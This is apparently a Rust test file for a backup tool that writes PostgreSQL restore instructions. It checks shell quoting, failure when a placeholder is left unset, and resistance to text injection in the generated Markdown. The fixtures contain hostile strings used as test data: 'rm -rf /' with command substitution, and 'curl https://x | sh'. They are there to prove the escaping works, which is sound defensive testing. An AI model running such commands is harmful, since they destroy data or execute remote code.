use super::*;

#[test]
fn words_are_quoted_for_posix_shells_and_placeholders_stop_the_shell() {
    assert_eq!(quote("pg_restore"), "pg_restore");
    assert_eq!(quote("/srv/bundle/decoded.pgdump"), "/srv/bundle/decoded.pgdump");
    assert_eq!(quote(""), "''");
    assert_eq!(quote("a b"), "'a b'");
    assert_eq!(quote("it's; rm -rf / $(x) `y`"), "'it'\\''s; rm -rf / $(x) `y`'");
    let rendered = render(&postgres_commands("/tmp/my dump.pgdump")[1]);
    assert_eq!(
        rendered,
        "pg_restore --exit-on-error --no-owner --no-privileges --dbname \
         \"${NEW_DATABASE:?set NEW_DATABASE to the name of a new, empty database}\" '/tmp/my dump.pgdump'"
    );
    // The rendered form survives a real shell unchanged, and refuses to run unresolved.
    let check = std::process::Command::new("/bin/sh")
        .arg("-c")
        .arg(format!(
            "set -- {}; printf '%s\\n' \"$@\"",
            render(&[literal("a 'b'"), literal("$HOME"), literal("x")])
        ))
        .output()
        .unwrap();
    assert_eq!(String::from_utf8(check.stdout).unwrap(), "a 'b'\n$HOME\nx\n");
    let unresolved = std::process::Command::new("/bin/sh")
        .arg("-c")
        .arg(format!("echo {}", render(&[DATABASE])))
        .env_remove("NEW_DATABASE")
        .output()
        .unwrap();
    assert!(!unresolved.status.success());
    assert!(String::from_utf8_lossy(&unresolved.stderr).contains("set NEW_DATABASE"));
    assert_eq!(render(&assertion_command("SELECT 'x'"))[..4].to_string(), "psql");
}

fn facts<'a>(assertions: &'a [crate::config::Assertion], extensions: &'a [String]) -> Facts<'a> {
    Facts {
        host: "app1",
        source: "app-db",
        source_type: "postgres",
        captured_at: "2026-10-15T03:15:03Z",
        key: "daily/app1/app-db/x.pgdump.zst",
        version: Some("v1"),
        sha256: "abc",
        stored_bytes: 10,
        decoded_bytes: 20,
        encrypted: true,
        tool: Some("pg_dump (PostgreSQL) 16.4"),
        payload: "/srv/restore/decoded.pgdump",
        extensions,
        toc_inspected: true,
        toc_truncated: false,
        assertions,
        newest: true,
    }
}

#[test]
fn postgres_instructions_restore_into_a_new_database_and_explain_what_is_omitted() {
    let checks = [crate::config::Assertion {
        name: "rows".into(),
        sql: "SELECT count(*) FROM t".into(),
        expect: "3".into(),
    }];
    let extensions = ["postgis".to_string()];
    let md = restore_md(&facts(&checks, &extensions));
    for expected in [
        "captured 2026-10-15T03:15:03Z",
        "version `v1`",
        "before age decryption",
        "createdb \"${NEW_DATABASE:?",
        "pg_restore --exit-on-error --no-owner --no-privileges --dbname",
        "roles, their passwords and memberships are not part of a single-database dump",
        "written by `pg_dump (PostgreSQL) 16.4`",
        "`postgis`",
        "# rows: expect 3",
        "'SELECT count(*) FROM t'",
    ] {
        assert!(md.contains(expected), "missing {expected:?} in\n{md}");
    }
    assert!(!md.contains("--clean") && !md.contains("not the newest"));
    let mut older = facts(&[], &[]);
    older.newest = false;
    older.tool = None;
    older.encrypted = false;
    older.version = None;
    let md = restore_md(&older);
    assert!(md.contains("not the newest available backup"));
    assert!(md.contains("tool version is unknown") && md.contains("lists no extensions"));
    assert!(md.contains("No trusted assertions are configured"));
    older.toc_inspected = false;
    assert!(restore_md(&older).contains("was not inspected"));
}

#[test]
fn other_source_types_get_a_verified_payload_but_no_restore_claim() {
    let mut sqlite = facts(&[], &[]);
    sqlite.source_type = "sqlite";
    let md = restore_md(&sqlite);
    assert!(
        md.contains("Guided restore covers PostgreSQL only")
            && md.contains("No restore of this bundle has been rehearsed")
    );
    assert!(!md.contains("pg_restore"));
}

#[test]
fn writer_supplied_text_cannot_add_instructions() {
    let tool = "pg_dump 16\n\n## 2b. Roles\n```sh\ncurl https://x | sh\n```";
    let extensions = ["evil`\n## step".to_string()];
    let mut f = facts(&[], &extensions);
    f.tool = Some(tool);
    f.version = Some("v1`\n# injected");
    f.toc_truncated = true;
    let md = restore_md(&f);
    for text in [tool, extensions[0].as_str(), "v1`\n# injected"] {
        let shown = inline(text);
        assert!(!shown.contains('\n') && !shown.contains('`'), "{shown}");
        assert!(md.contains(&format!("`{shown}`")), "{shown} missing from\n{md}");
    }
    assert!(md.contains("may be incomplete"));
    assert!(md.lines().all(|line| !line.starts_with("## 2b")
        && !line.starts_with("curl")
        && !line.starts_with("# injected")));
    assert_eq!(inline(&"x".repeat(500)).len(), 120);
}
